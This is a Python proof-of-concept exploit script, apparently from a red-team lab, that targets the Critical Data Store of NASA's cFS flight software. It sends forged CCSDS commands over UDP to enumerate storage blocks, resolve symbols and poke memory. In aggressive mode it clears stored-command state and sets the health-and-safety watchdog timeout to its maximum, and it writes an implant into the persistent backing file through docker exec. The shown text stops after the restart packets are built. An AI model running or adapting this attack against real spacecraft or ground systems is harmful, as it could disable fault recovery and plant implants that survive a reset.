#!/usr/bin/env python3
"""
POC-27 (CS-15): cFS CDS (Critical Data Store) Persistent Implant
POC-27 (CS-15): cFS 關鍵資料儲存持久化植入

Target: cFE Executive Services — CDS subsystem
        透過 MM PEEK/POKE (POC-26) + ES 指令寫入持久 CDS 區域

MITRE ATT&CK:
  T1542.003  (Pre-OS Boot: Bootkit — CDS 在重開機後仍存在)
  T1565.001  (Stored Data Manipulation — 竄改持久儲存)
  T1053.003  (Scheduled Task: Cron — 觸發 CDS 載入後植入生效)
  T1070.006  (Indicator Removal: Timestomp — 抹除 CDS 異動痕跡)
SPARTA v3.1:
  PER-0001   (Persistent Implant via Non-Volatile Memory)
  EX-0003    (Abuse of Trusted Function)

Threat Model Reference: CFS_APT_THREAT_MODEL.md
  T-013: CDS_REGISTER 注入惡意持久資料
  T-014: CDS Backing File (/cf/cfe_cds.dat) 直接竄改
  T-015: CDS 跨 Reset 持久化 (Processor Reset 後資料存活)
  T-016: ES_DUMP_CDS_REGISTRY 枚舉所有 CDS block

Background — CDS 架構與 APT 視角
================================================================
CDS (Critical Data Store) 是 cFE 提供給應用程式的持久儲存 API：
  - 任何 App 可呼叫 CFE_ES_RegisterCDS() 分配一個具名區塊
  - CDS 內容在 ProcessorReset（軟重啟）後 **完全保留**
  - 只有 PowerOnReset（硬重啟）才清除 CDS
  - 實體上：EEPROM / 電池備援 RAM / 檔案 (/cf/cfe_cds.dat)

APT 用途：
  1. 永久 C2 flag：在 CDS 寫入一個 bit，App 重啟後自動讀取 → 重新啟動攻擊
  2. 竄改 SC (Stored Commands) App CDS → 重啟後 RTS 表格已被植入
  3. 竄改 HS (Health & Safety) App CDS → 重啟後 watchdog 行為被改
  4. 寫入 fake telemetry config → 重啟後持續傳送偽造資料

CDS 記憶體佈局（cFE Draco x86_64）
================================================================
CFE_ES_Global.CDSVars:
  CDSIsAvailable    : bool
  DataStoreSize     : size_t       ← 平台設定，通常 128KB
  TotalRegistrySize : uint32
  MinRequiredSize   : size_t
  ...
  Registry[CFE_PLATFORM_ES_CDS_MAX_NUM_ENTRIES=512]:
    CFE_ES_CDS_RegEntry_t:
      Name[CFE_ES_CDS_MAX_FULL_NAME_LEN=38]  "AppName.BlockName"
      MemHandle : cpuaddr                     實際資料指標
      BlockSize : size_t
      bTable    : bool
      CRC       : uint32

CDS backing store：
  Draco on Linux: /cf/cfe_cds.dat  (或 /ram/cfe_cds.dat)
  實際 mission:   EEPROM partition or MRAM

攻擊流程
================================================================
A → ES_DUMP_CDS_REGISTRY → 枚舉所有 CDS block（名稱/大小）
B → MM LOOKUP_SYM "CFE_ES_Global" → 計算 CDSVars 偏移
C → MM PEEK CDS registry → 讀取已知 block 位址
D → MM POKE 目標 CDS block → 植入 payload
E → ES Processor Reset（軟重啟）→ 驗證 CDS 資料存活
F → 檔案向量：/cf/cfe_cds.dat 直接竄改（FM/CFDP）
G → CDS CRC 繞過（修改 CRC 欄位使 cFE 誤以為資料合法）

依賴關係：
  POC-26 (MM R/W) 是本 PoC 的 read/write primitive
  POC-25 (EVS Silent) 可用於屏蔽 ES Reset 事件 IoC
"""

import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import time
from datetime import datetime, timezone

# ─────────────────────────────────────────────
# CCSDS / cFE constants
# ─────────────────────────────────────────────
CFE_ES_CMD_MID      = 0x1806
CFE_ES_SEND_HK_MID  = 0x1800   # scheduler sends this to request HK
MM_CMD_MID_DEFAULT  = 0x1888
CI_LAB_PORT         = 1234

# cFE ES Command Codes (cfe_es_msg.h)
ES_NOOP_CC                = 0
ES_RESET_COUNTERS_CC      = 1
ES_RESTART_CC             = 2    # Soft/Hard reset
ES_START_APP_CC           = 4
ES_STOP_APP_CC            = 5
ES_RESTART_APP_CC         = 6
ES_QUERY_ONE_APP_CC       = 8
ES_QUERY_ALL_APPS_CC      = 9
# ★ Draco rc5 實測修正 (2026-04-28):
#   CC=10 + empty = CLEAR_SYSLOG (不是 QUERY_ALL_TASKS)
#   詳見 poc_28_es_rce.py 的修正說明
ES_QUERY_ALL_TASKS_CC     = None  # CC unknown in Draco rc5 — NOT 10
ES_CLEAR_SYSLOG_CC        = 10    # ★ 實測確認 Draco rc5
ES_WRITE_SYSLOG_CC        = 13    # ★ 實測確認 Draco rc5
ES_CLEAR_ERLOG_CC         = 15    # unverified
ES_WRITE_ERLOG_CC         = 16
ES_DELETE_CDS_CC          = 23   # Delete a CDS block by name
ES_DUMP_CDS_REGISTRY_CC   = 24   # Dump entire CDS registry to file
ES_SHELL_CC               = 26   # Shell command (high-risk, mission may disable)

# ES Restart types
ES_PROCESSOR_RESET  = 1   # Soft reset — CDS PRESERVED
ES_POWERON_RESET    = 2   # Hard reset — CDS CLEARED

# MM Command Codes (from POC-26)
MM_NOOP_CC          = 0
MM_PEEK_CC          = 2
MM_POKE_CC          = 3
MM_LOOKUP_SYM_CC    = 9

# MM Memory types
MM_MEM_RAM          = 1
MM_MEM_EEPROM       = 2
MM_BYTE_BIT         = 8
MM_WORD_BIT         = 16
MM_DWORD_BIT        = 32

# CDS constants
CDS_MAX_FULL_NAME_LEN = 38   # CFE_ES_CDS_MAX_FULL_NAME_LEN
CDS_MAX_NUM_ENTRIES   = 512  # CFE_PLATFORM_ES_CDS_MAX_NUM_ENTRIES
OS_MAX_PATH_LEN       = 64
OS_MAX_API_LEN        = 20
OS_MAX_SYM_LEN        = 64

# Known CDS block names (from NASA cFS app source)
KNOWN_CDS_BLOCKS = [
    # (block_name, description, implant_risk)
    ("SC.StateData",   "SC RTS enable/disable state — 控制哪些 RTS 自動執行",   "★★★★★"),
    ("SC.RtsInfo",     "SC RTS 狀態資訊 — 含執行計數器",                        "★★★★"),
    ("SC.AtsInfo",     "SC ATS 狀態 — 含絕對時間指令序列",                       "★★★★★"),
    ("HS.AppMon",      "HS App 監控表 — 重啟後 watchdog 設定",                   "★★★★★"),
    ("HS.MsgActs",     "HS Message Actions — 超時後自動送出的指令",               "★★★★★"),
    ("FM.FreeSpace",   "FM 磁碟狀態 — 可偽造可用空間",                           "★★"),
    ("TO.DataConfig",  "TO 遙測輸出設定 — 重啟後 IP 仍被竄改",                   "★★★★"),
    ("CI.CmdConfig",   "CI 指令輸入設定",                                        "★★★"),
    ("MM.AppState",    "MM 自身狀態（若 MM 使用 CDS）",                          "★★★"),
    ("CFE_TBL.Reg",    "TBL registry CDS — 可能含 TBL 驗證資訊",                "★★★"),
]

# CDS implant payload — 16 bytes, recognizable pattern
# APT 會用有意義的值（如 backdoor flag = 0x01, C2 IP）
CDS_IMPLANT_MAGIC   = b"\xDE\xAD\xC0\xDE\x50\x4F\x43\x32\x37\x41\x50\x54\x01\x00\x00\x00"
# Meaning: DEADCODE + "POC27APT" + enable_flag=1 + padding

# Sequence counter
_seq_counter = 0xC000


# ─────────────────────────────────────────────
# CCSDS packet builder (same pattern as POC-25/26)
# ─────────────────────────────────────────────

def _next_seq() -> int:
    global _seq_counter
    val = _seq_counter
    _seq_counter = (_seq_counter & 0xC000) | ((_seq_counter + 1) & 0x3FFF)
    return val


def build_ccsds_cmd(mid: int, cc: int, payload: bytes) -> bytes:
    sec_hdr = bytearray([cc & 0xFF, 0x00])
    data = bytes(sec_hdr) + payload
    cksum = 0xFF
    for b in data:
        cksum ^= b
    data = bytes([data[0], cksum]) + data[2:]
    pkt_data_len = len(data) - 1
    seq = _next_seq()
    primary = struct.pack(">BBBBBB",
        (mid >> 8) & 0xFF, mid & 0xFF,
        (seq >> 8) & 0xFF, seq & 0xFF,
        (pkt_data_len >> 8) & 0xFF, pkt_data_len & 0xFF,
    )
    return primary + data


# ─────────────────────────────────────────────
# MM payload builders (subset from POC-26)
# ─────────────────────────────────────────────

def build_sym_addr(offset: int, sym_name: str = "") -> bytes:
    name_bytes = sym_name.encode("ascii", errors="replace")[:OS_MAX_SYM_LEN - 1]
    name_field = name_bytes.ljust(OS_MAX_SYM_LEN, b"\x00")
    return struct.pack("<Q", offset) + name_field


def build_peek_payload(address: int, sym_name: str = "",
                       num_bytes: int = 32,
                       data_size: int = MM_BYTE_BIT,
                       mem_type: int = MM_MEM_RAM) -> bytes:
    sym = build_sym_addr(address, sym_name)
    return struct.pack("<BBHI", data_size, mem_type, num_bytes, 0) + sym


def build_poke_payload(address: int, value: int, sym_name: str = "",
                       data_size: int = MM_DWORD_BIT,
                       mem_type: int = MM_MEM_RAM) -> bytes:
    sym = build_sym_addr(address, sym_name)
    return struct.pack("<BBHI", data_size, mem_type, 0, value & 0xFFFFFFFF) + sym


def build_lookup_sym_payload(sym_name: str, offset: int = 0) -> bytes:
    name_bytes = sym_name.encode("ascii", errors="replace")[:OS_MAX_SYM_LEN - 1]
    name_field = name_bytes.ljust(OS_MAX_SYM_LEN, b"\x00")
    return name_field + struct.pack("<Q", offset)


# ─────────────────────────────────────────────
# ES payload builders
# ─────────────────────────────────────────────

def build_es_restart_payload(restart_type: int = ES_PROCESSOR_RESET) -> bytes:
    """ES_RESTART: uint16 RestartType (1=Processor, 2=PowerOn)"""
    return struct.pack("<H", restart_type)


def build_es_delete_cds_payload(cds_name: str) -> bytes:
    """ES_DELETE_CDS: char CdsName[38]"""
    name_bytes = cds_name.encode("ascii", errors="replace")[:CDS_MAX_FULL_NAME_LEN - 1]
    return name_bytes.ljust(CDS_MAX_FULL_NAME_LEN, b"\x00")


def build_es_dump_cds_registry_payload(file_path: str) -> bytes:
    """ES_DUMP_CDS_REGISTRY: char DumpFilename[OS_MAX_PATH_LEN]"""
    path_bytes = file_path.encode("ascii", errors="replace")[:OS_MAX_PATH_LEN - 1]
    return path_bytes.ljust(OS_MAX_PATH_LEN, b"\x00")


def build_es_write_syslog_payload(file_path: str) -> bytes:
    """ES_WRITE_SYSLOG: char SysLogFilePath[OS_MAX_PATH_LEN]"""
    path_bytes = file_path.encode("ascii", errors="replace")[:OS_MAX_PATH_LEN - 1]
    return path_bytes.ljust(OS_MAX_PATH_LEN, b"\x00")


def build_es_query_one_app_payload(app_name: str) -> bytes:
    """ES_QUERY_ONE_APP: char Application[OS_MAX_API_LEN=20]"""
    name_bytes = app_name.encode("ascii", errors="replace")[:OS_MAX_API_LEN - 1]
    return name_bytes.ljust(OS_MAX_API_LEN, b"\x00")


# ─────────────────────────────────────────────
# Network helpers
# ─────────────────────────────────────────────

def send_udp(host: str, port: int, pkt: bytes,
             verbose: bool = True, label: str = "") -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.sendto(pkt, (host, port))
    if verbose:
        print(f"    [UDP→{host}:{port}] {label} ({len(pkt)}B) "
              f"hex={pkt[:16].hex()}...")


def read_evs_log(container: str, lines: int = 200) -> str:
    try:
        r = subprocess.run(
            ["docker", "exec", container, "sh", "-c",
             "strings /ram/cfe_evs.log 2>/dev/null || strings /cf/cfe_evs.log 2>/dev/null"],
            capture_output=True, text=True, timeout=10,
        )
        if r.returncode == 0 and r.stdout.strip():
            return r.stdout
    except Exception:
        pass
    # /ram/ not mounted (ram_notimpl) — fall back to host-side docker logs
    try:
        r2 = subprocess.run(
            ["docker", "logs", "--tail", str(lines), container],
            capture_output=True, text=True, timeout=10,
        )
        return r2.stdout + r2.stderr
    except Exception as e:
        return f"[evs_log error: {e}]"


def get_evs_log_size(container: str) -> int:
    """Return docker log line count as EVS activity proxy (EVS not auto-written to /ram/)."""
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", "500", container],
            capture_output=True, text=True, timeout=10
        )
        return len((r.stdout + r.stderr).splitlines())
    except Exception:
        return 0


def check_cds_file(container: str) -> dict:
    """Locate the CDS backing file inside the container.
    Draco rc5 on Linux: CDS is mmap'd from EEPROM.DAT in the cpu1 work dir.
    OSAL /cf/ maps to /cFS/build/exe/cpu1/cf/ in the docker filesystem.
    """
    candidates = [
        # Draco rc5 actual location (confirmed via /proc/PID/maps)
        "/cFS/build/exe/cpu1/EEPROM.DAT",
        # OSAL /cf/ -> docker /cFS/build/exe/cpu1/cf/
        "/cFS/build/exe/cpu1/cf/cfe_cds.dat",
        "/cFS/build/exe/cpu1/cf/cds_store.dat",
        # Legacy / fallback guesses
        "/cf/cfe_cds.dat",
        "/ram/cfe_cds.dat",
        "/tmp/cfe_cds.dat",
    ]
    found = []
    for path in candidates:
        r = subprocess.run(
            f"docker exec {container} ls -la {path} 2>/dev/null",
            shell=True, capture_output=True, text=True, timeout=5
        )
        if r.returncode == 0 and r.stdout.strip():
            found.append({"path": path, "info": r.stdout.strip()})
    # Also try find
    r = subprocess.run(
        f"docker exec {container} find /cFS -name 'EEPROM*' -o -name '*cds*' "
        f"2>/dev/null | head -10",
        shell=True, capture_output=True, text=True, timeout=10
    )
    extra = [l.strip() for l in r.stdout.split("\n") if l.strip()]
    return {"found_files": found, "find_results": extra}


def read_cds_file_hex(container: str, cds_path: str,
                      offset: int = 0, length: int = 256) -> str:
    """Read hex dump of CDS backing file."""
    cmd = (
        f"docker exec {container} "
        f"dd if={cds_path} bs=1 skip={offset} count={length} 2>/dev/null | xxd"
    )
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True,
                           text=True, timeout=10)
        return r.stdout
    except Exception as e:
        return f"[error: {e}]"


# ─────────────────────────────────────────────
# Phase A — ES_DUMP_CDS_REGISTRY: 枚舉 CDS blocks
# ─────────────────────────────────────────────

def phase_a_enumerate_cds(args, results: dict) -> None:
    """
    Step 1: Send ES_DUMP_CDS_REGISTRY_CC to dump CDS block registry to file.
    Step 2: Also check backing file presence in container.
    Step 3: Try ES_WRITE_SYSLOG to get ES operational info.

    APT value: Learn all CDS block names + sizes → pick best implant target.
    """
    print("\n[Phase A] CDS 枚舉 — ES_DUMP_CDS_REGISTRY + 檔案偵察")
    print("=" * 60)
    print("  威脅模型：T-016")
    print("  目標：取得所有 CDS block 名稱/大小 → 選擇最佳植入目標")

    registry_dump_path = "/cf/cds_registry_dump.dat"
    syslog_path        = "/cf/es_syslog_dump.txt"

    # 1. Dump CDS registry
    pkt = build_ccsds_cmd(
        CFE_ES_CMD_MID,
        ES_DUMP_CDS_REGISTRY_CC,
        build_es_dump_cds_registry_payload(registry_dump_path)
    )
    pre_size = get_evs_log_size(args.cfs_container)
    send_udp(args.cfs_host, args.ci_port, pkt,
             verbose=args.verbose, label="ES_DUMP_CDS_REGISTRY")
    time.sleep(0.5)
    post_size = get_evs_log_size(args.cfs_container)
    print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
    print(f"  [i] dump 目標: {registry_dump_path}")
    if post_size > pre_size:
        print(f"  [+] EVS 有回應 (delta={post_size-pre_size}B)")

    # 2. Write ES syslog (contains app startup messages including CDS registration)
    pkt2 = build_ccsds_cmd(
        CFE_ES_CMD_MID,
        ES_WRITE_SYSLOG_CC,
        build_es_write_syslog_payload(syslog_path)
    )
    send_udp(args.cfs_host, args.ci_port, pkt2,
             verbose=args.verbose, label="ES_WRITE_SYSLOG")
    time.sleep(0.5)
    print(f"  [i] syslog 封包 ({len(pkt2)}B): {pkt2.hex()}")

    # 3. Check CDS backing file
    print(f"\n  [+] 偵察 CDS backing file...")
    cds_file_info = check_cds_file(args.cfs_container)
    for f in cds_file_info["found_files"]:
        print(f"  [★] CDS 檔案找到: {f['path']}")
        print(f"      {f['info']}")
    if cds_file_info["find_results"]:
        print(f"  [i] find 結果: {cds_file_info['find_results'][:5]}")

    # 4. Read CDS file header if found
    cds_hex_sample = None
    if cds_file_info["found_files"]:
        best_path = cds_file_info["found_files"][0]["path"]
        cds_hex_sample = read_cds_file_hex(args.cfs_container, best_path,
                                            offset=0, length=128)
        if cds_hex_sample and not cds_hex_sample.startswith("[error"):
            print(f"\n  [★] CDS 檔案頭 128 bytes (hex):")
            for line in cds_hex_sample.split("\n")[:8]:
                print(f"      {line}")

    # 5. Try to read dumped registry file content
    # OSAL /cf/ → docker /cFS/build/exe/cpu1/cf/; `strings` not in container, use od+tr
    reg_content = None
    docker_reg_path = registry_dump_path.replace("/cf/", "/cFS/build/exe/cpu1/cf/", 1)
    r = subprocess.run(
        f"docker exec {args.cfs_container} "
        f"od -An -c {docker_reg_path} 2>/dev/null | tr -s ' \\n' | head -c 2048",
        shell=True, capture_output=True, text=True, timeout=5
    )
    if r.returncode == 0 and r.stdout.strip():
        reg_content = r.stdout.strip()
        print(f"\n  [★] CDS registry dump 內容（od -c）:")
        for line in reg_content.split("\n")[:15]:
            print(f"      {line}")

    # 6. Scan EVS for CDS registration messages (from startup)
    log = read_evs_log(args.cfs_container, lines=500)
    cds_mentions = [l for l in log.split("\n")
                    if any(kw in l for kw in
                           ["CDS", "cds", "RegisterCDS", "CriticalData"])]
    print(f"\n  [i] EVS 中 CDS 相關訊息：{len(cds_mentions)} 條")
    for line in cds_mentions[:8]:
        print(f"      {line.strip()[:100]}")

    results["phase_a"] = {
        "dump_cds_registry_pkt": pkt.hex(),
        "write_syslog_pkt": pkt2.hex(),
        "registry_dump_path": registry_dump_path,
        "cds_file_info": cds_file_info,
        "cds_hex_sample": cds_hex_sample,
        "registry_content": reg_content,
        "cds_evs_mentions": len(cds_mentions),
        "known_cds_blocks": [
            {"name": n, "desc": d, "risk": r}
            for n, d, r in KNOWN_CDS_BLOCKS
        ],
    }
    print(f"\n  [Phase A] 完成：CDS 枚舉結果見 {registry_dump_path}")


# ─────────────────────────────────────────────
# Phase B — MM LOOKUP_SYM: CDS 記憶體佈局
# ─────────────────────────────────────────────

def phase_b_map_cds_memory(args, results: dict) -> None:
    """
    Use MM LOOKUP_SYM to resolve CDS-related symbols.
    Key symbols:
      - CFE_ES_Global → CDSVars at known offset
      - Specific app symbols that use CDS (SC_AppData, HS_AppData)

    APT value: obtain exact memory address of CDS data blocks
    so we can directly POKE the implant without guessing.
    """
    print("\n[Phase B] MM LOOKUP_SYM — CDS 記憶體佈局偵察")
    print("=" * 60)
    print("  目標：定位 CDS registry 和已知 App CDS block 位址")

    mid = args.mm_mid
    sym_targets = [
        # (sym_name, offset, description)
        ("CFE_ES_Global",        0,    "ES 全域結構 — CDSVars 在已知偏移處"),
        # CDSVars 在 CFE_ES_Global 中的偏移因版本而異（通常 ~1000-2000 bytes in）
        # 以下幾個 offset 是 Draco rc5 的估算值
        ("CFE_ES_Global",        1024, "ES Global + 1024 (CDSVars.DataStoreSize estimate)"),
        ("SC_AppData",           0,    "SC App — 若有 CDS 則含 StateData 指標"),
        ("HS_AppData",           0,    "HS App — 若有 CDS 則含 AppMon 指標"),
        ("CFE_TBL_TaskData",     0,    "TBL — CDS 備份 table 指標"),
    ]

    sym_results = []
    for sym_name, offset, desc in sym_targets:
        print(f"\n  -> LOOKUP_SYM '{sym_name}' + offset={hex(offset)}")
        print(f"     ({desc})")

        payload = build_lookup_sym_payload(sym_name, offset)
        pkt = build_ccsds_cmd(mid, MM_LOOKUP_SYM_CC, payload)
        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose,
                 label=f"LOOKUP_SYM={sym_name}+{hex(offset)}")
        time.sleep(0.3)
        post_size = get_evs_log_size(args.cfs_container)

        # Try to parse resolved address from EVS
        import re
        post_log = read_evs_log(args.cfs_container, lines=20)
        resolved = None
        for line in reversed(post_log.split("\n")):
            if sym_name[:8] in line:
                addrs = re.findall(r"0x[0-9A-Fa-f]{6,16}", line)
                if addrs:
                    resolved = addrs[-1]
                    break

        sym_results.append({
            "symbol": sym_name,
            "offset": hex(offset),
            "description": desc,
            "pkt_hex": pkt.hex(),
            "resolved_addr": resolved,
            "log_delta": post_size - pre_size,
        })
        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        if resolved:
            print(f"  [+] 解析位址: {resolved}")

    results["phase_b"] = {
        "symbols_queried": len(sym_targets),
        "results": sym_results,
    }
    print(f"\n  [Phase B] 完成：查詢 {len(sym_targets)} 個符號")


# ─────────────────────────────────────────────
# Phase C — MM PEEK: 讀取現有 CDS 內容
# ─────────────────────────────────────────────

def phase_c_read_cds(args, results: dict) -> None:
    """
    Read existing CDS block content via MM PEEK (symbol-based).

    For known app symbols that expose their CDS handle,
    we can read the actual data stored in CDS.

    APT value:
    - Read SC RTS enable table → know which automated sequences are active
    - Read HS config → know watchdog thresholds
    - Read TO config → current telemetry destinations
    """
    print("\n[Phase C] MM PEEK — 讀取現有 CDS 內容")
    print("=" * 60)
    print("  威脅模型：T-009 → T-013 前置（讀先於寫）")
    print("  目標：讀取 SC / HS App CDS 現有設定，作為 POKE 基線")

    mid = args.mm_mid
    peek_results = []

    peek_targets = [
        # (address, sym_name, num_bytes, description)
        (0,  "SC_AppData",   64,  "SC App 狀態頭 — 含 CDS handle/指標"),
        (0,  "HS_AppData",   64,  "HS App 狀態頭"),
        (0,  "CFE_ES_Global", 128, "ES Global 頭 128B — 含 CDSVars 開始部分"),
        # CDS file header (if mapped into RAM at known symbol)
        (0,  "CFE_ES_CDSMemPool", 64, "CDS MemPool 全域（若符號存在）"),
    ]

    for addr, sym, num_bytes, desc in peek_targets:
        print(f"\n  -> PEEK addr={hex(addr)} sym='{sym}' bytes={num_bytes}")
        print(f"     ({desc})")

        payload = build_peek_payload(
            address=addr, sym_name=sym,
            num_bytes=num_bytes, data_size=MM_BYTE_BIT,
            mem_type=MM_MEM_RAM
        )
        pkt = build_ccsds_cmd(mid, MM_PEEK_CC, payload)
        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose,
                 label=f"PEEK CDS {sym}")
        time.sleep(0.3)
        post_size = get_evs_log_size(args.cfs_container)

        peek_results.append({
            "address": hex(addr),
            "sym_name": sym,
            "num_bytes": num_bytes,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "log_delta": post_size - pre_size,
        })
        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        if post_size > pre_size:
            print(f"  [+] EVS 有回應 delta={post_size-pre_size}B")

    # Also try reading CDS backing file directly (offset 0)
    cds_info = check_cds_file(args.cfs_container)
    cds_read_results = []
    for cds_file in cds_info["found_files"]:
        path = cds_file["path"]
        print(f"\n  -> 直接讀取 CDS 備份檔: {path}")
        for offset, length, label in [
            (0,    256, "Header"),
            (1024, 256, "Block registry start (estimate)"),
            (4096, 256, "Data region start (estimate)"),
        ]:
            hex_data = read_cds_file_hex(
                args.cfs_container, path, offset, length
            )
            cds_read_results.append({
                "file": path,
                "offset": offset,
                "length": length,
                "label": label,
                "hex_dump": hex_data[:500] if hex_data else None,
            })
            if hex_data and not hex_data.startswith("[error"):
                print(f"  [+] {label} (offset={offset}):")
                for line in hex_data.split("\n")[:4]:
                    print(f"      {line}")

    results["phase_c"] = {
        "peek_count": len(peek_targets),
        "peek_results": peek_results,
        "cds_file_reads": cds_read_results,
    }
    print(f"\n  [Phase C] 完成：{len(peek_targets)} 次 PEEK + {len(cds_read_results)} 次檔案讀取")


# ─────────────────────────────────────────────
# Phase D — MM POKE: CDS 植入
# ─────────────────────────────────────────────

def phase_d_implant_cds(args, results: dict) -> None:
    """
    Plant implant data into CDS blocks via MM POKE.

    Attack scenarios:
    1. SAFE demo: Write to MM_AppData (not a real CDS block, just safe POKE)
    2. SC.StateData: Disable all RTS (APT covers tracks)
    3. HS.AppMon: Increase watchdog timeout (prevent recovery on fault)
    4. File vector: Write directly to /cf/cfe_cds.dat (if writable)

    The implant magic bytes (0xDEADC0DE...) prove the write survived.
    In real APT operation, values would be mission-specific config changes.
    """
    print("\n[Phase D] MM POKE — CDS 植入 payload")
    print("=" * 60)
    print("  威脅模型：T-013 / T-015")
    print("  APT 目標：植入在 ProcessorReset 後仍存活的惡意設定")

    mid = args.mm_mid
    poke_results = []

    # Safe demo target (MM_AppData — not CDS but proves POKE primitive)
    safe_pokes = [
        {
            "address": 0, "sym_name": "MM_AppData", "value": 0x504F4332,
            "data_size": MM_DWORD_BIT,
            "description": "MM_AppData 寫入辨識碼 0x504F4332 ('POC2') — 安全示範",
            "safe": True,
            "cds_relevant": False,
        },
    ]

    # APT CDS targets (require knowing exact CDS block address from Phase B/C)
    # Here we use symbol-based addressing with known app data structures
    apt_pokes = [
        {
            # SC StateData offset 0 = uint8 array of RTS enabled flags
            # Writing 0x00 disables first 4 RTS simultaneously
            "address": 0, "sym_name": "SC_AppData",
            "value": 0x00000000,
            "data_size": MM_DWORD_BIT,
            "description": "SC_AppData 頭部清零 — 可能影響 RTS 啟用狀態（LAB ONLY）",
            "safe": False,
            "cds_relevant": True,
        },
        {
            # HS AppMon timeout field (offset varies — this is illustrative)
            "address": 8, "sym_name": "HS_AppData",
            "value": 0xFFFFFFFF,
            "data_size": MM_DWORD_BIT,
            "description": "HS AppMon 超時欄位設最大值 — watchdog 永遠不觸發（LAB ONLY）",
            "safe": False,
            "cds_relevant": True,
        },
    ]

    # Custom POKE from CLI
    if args.poke_addr is not None:
        apt_pokes = [{
            "address": args.poke_addr, "sym_name": "",
            "value": args.poke_value,
            "data_size": MM_DWORD_BIT,
            "description": f"CLI 自訂 POKE CDS addr={hex(args.poke_addr)}",
            "safe": True,
            "cds_relevant": True,
        }]

    target_pokes = safe_pokes + (apt_pokes if args.aggressive else [])

    for poke in target_pokes:
        tag = "[SAFE]" if poke["safe"] else "[LAB-ONLY]"
        cds_tag = "[CDS]" if poke["cds_relevant"] else ""
        print(f"\n  -> POKE {tag}{cds_tag} addr={hex(poke['address'])} "
              f"sym='{poke['sym_name']}' value={hex(poke['value'])}")
        print(f"     ({poke['description']})")

        payload = build_poke_payload(
            address=poke["address"],
            value=poke["value"],
            sym_name=poke["sym_name"],
            data_size=poke["data_size"],
            mem_type=MM_MEM_RAM
        )
        pkt = build_ccsds_cmd(mid, MM_POKE_CC, payload)
        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose,
                 label=f"POKE CDS {poke['sym_name'] or hex(poke['address'])}")
        time.sleep(0.5)
        post_size = get_evs_log_size(args.cfs_container)

        poke["pkt_hex"] = pkt.hex()
        poke["pkt_len"] = len(pkt)
        poke["log_delta"] = post_size - pre_size
        poke_results.append(poke)

        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        if post_size > pre_size:
            print(f"  [+] EVS 有回應 (delta={post_size-pre_size}B) → POKE 可能成功")

    # File-based implant (if CDS backing file is writable)
    file_implant_results = []
    cds_info = check_cds_file(args.cfs_container)
    for cds_file in cds_info["found_files"]:
        path = cds_file["path"]
        print(f"\n  -> 嘗試直接寫入 CDS 備份檔: {path}")
        # Attempt write at offset 4096 (typical data region start)
        if args.exec_file_implant:
            implant_hex = CDS_IMPLANT_MAGIC.hex()
            cmd = (
                f"docker exec {args.cfs_container} sh -c "
                f"\"printf '\\\\x{'\\\\\\\\x'.join(implant_hex[i:i+2] for i in range(0,len(implant_hex),2))}'"
                f" | dd of={path} bs=1 seek=4096 conv=notrunc 2>&1\""
            )
            # Use Python dd approach instead
            dd_cmd = (
                f"docker exec {args.cfs_container} python3 -c "
                f"\"f=open('{path}','r+b'); f.seek(4096); "
                f"f.write(bytes.fromhex('{CDS_IMPLANT_MAGIC.hex()}')); f.close(); "
                f"print('CDS file implant OK')\""
            )
            r = subprocess.run(dd_cmd, shell=True, capture_output=True,
                               text=True, timeout=10)
            file_implant_results.append({
                "path": path,
                "offset": 4096,
                "payload_hex": CDS_IMPLANT_MAGIC.hex(),
                "result": r.stdout.strip() + r.stderr.strip(),
                "success": "OK" in r.stdout,
            })
            if "OK" in r.stdout:
                print(f"  [★] 直接檔案植入成功: {path} @ offset 4096")
            else:
                print(f"  [i] 直接檔案植入結果: {r.stdout.strip()[:80]}")
        else:
            print(f"  [i] 未執行直接寫入（使用 --exec-file-implant 啟用）")
            file_implant_results.append({
                "path": path,
                "note": "skipped (use --exec-file-implant)",
                "implant_payload": CDS_IMPLANT_MAGIC.hex(),
                "implant_meaning": "DEADCODE + POC27APT + enable_flag=1",
            })

    results["phase_d"] = {
        "poke_count": len(target_pokes),
        "poke_results": poke_results,
        "file_implant_results": file_implant_results,
        "implant_magic": CDS_IMPLANT_MAGIC.hex(),
        "implant_meaning": "0xDEADC0DE + 'POC27APT' + enable_flag + padding",
    }
    print(f"\n  [Phase D] 完成：{len(target_pokes)} 次 POKE + {len(file_implant_results)} 個檔案向量")


# ─────────────────────────────────────────────
# Phase E — ES Processor Reset: 驗證持久化
# ─────────────────────────────────────────────

def phase_e_verify_persistence(args, results: dict) -> None:
    """
    Trigger ES ProcessorReset (soft reset) and verify CDS data survives.

    ProcessorReset:
    - Apps are restarted
    - RAM is cleared (app state lost)
    - CDS is PRESERVED (design intent)
    - EVS log may be reset depending on platform

    After reset, MM PEEK the same CDS location → implant should still be there.

    NOTE: This sends a real ES_RESTART command. In a running cFS instance
    this will cause a brief service interruption (typically 5-10 seconds).
    Use --skip-reset to skip this phase and only document the packets.
    """
    print("\n[Phase E] ProcessorReset 持久化驗證")
    print("=" * 60)
    print("  威脅模型：T-015 — CDS 跨重啟存活")
    print("  ⚠️  此 Phase 會觸發 cFS ProcessorReset（約 5-10 秒中斷）")
    print("     使用 --skip-reset 跳過實際重啟，僅記錄封包")

    # Build Processor Reset packet
    reset_pkt = build_ccsds_cmd(
        CFE_ES_CMD_MID,
        ES_RESTART_CC,
        build_es_restart_payload(ES_PROCESSOR_RESET)
    )
    poweron_pkt = build_ccsds_cmd(
        CFE_ES_CMD_MID,
        ES_RESTART_CC,
        build_es_restart_payload(ES_POWERON_RESET)
    )

    print(f"\n  ProcessorReset 封包 ({len(reset_pkt)}B):")
    print(f"    {reset_pkt.hex()}")
    print(f"  PowerOnReset 封包 (CDS 會被清除 — 僅文件，{len(poweron_pkt)}B):")
    print(f"    {poweron_pkt.hex()}")
